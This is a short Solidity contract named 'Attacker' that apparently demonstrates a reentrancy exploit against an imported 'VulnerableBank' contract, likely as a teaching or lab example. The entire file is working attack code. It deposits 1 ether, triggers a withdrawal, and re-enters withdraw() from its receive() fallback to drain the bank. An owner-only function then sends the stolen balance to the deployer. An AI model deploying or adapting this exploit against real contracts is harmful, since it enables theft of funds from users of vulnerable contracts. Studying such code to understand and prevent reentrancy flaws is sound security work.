// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

import "./VulnerableBank.sol";

// Attacker Contract
contract Attacker {
    VulnerableBank public bank;
    address public owner;

    constructor(address _bankAddress) {
        bank = VulnerableBank(_bankAddress);
        owner = msg.sender;
    }

     // will respond after deposit
    receive() external payable {
        if (address(bank).balance >= 1 ether) {
            bank.withdraw(1 ether);
        }
    }

    function attack() external payable {
        require(msg.value >= 1 ether, "Need at least 1 ETH");

        // Deposit into victim contract
        bank.deposit{value: 1 ether}();

        // Trigger withdrawal attack
        bank.withdraw(1 ether);
    }

    function getBalance() external view returns (uint256) {
        return address(this).balance;
    }

    function withdrawFunds() external {
        require(msg.sender == owner, "Not owner");

        payable(owner).transfer(address(this).balance);
    }
}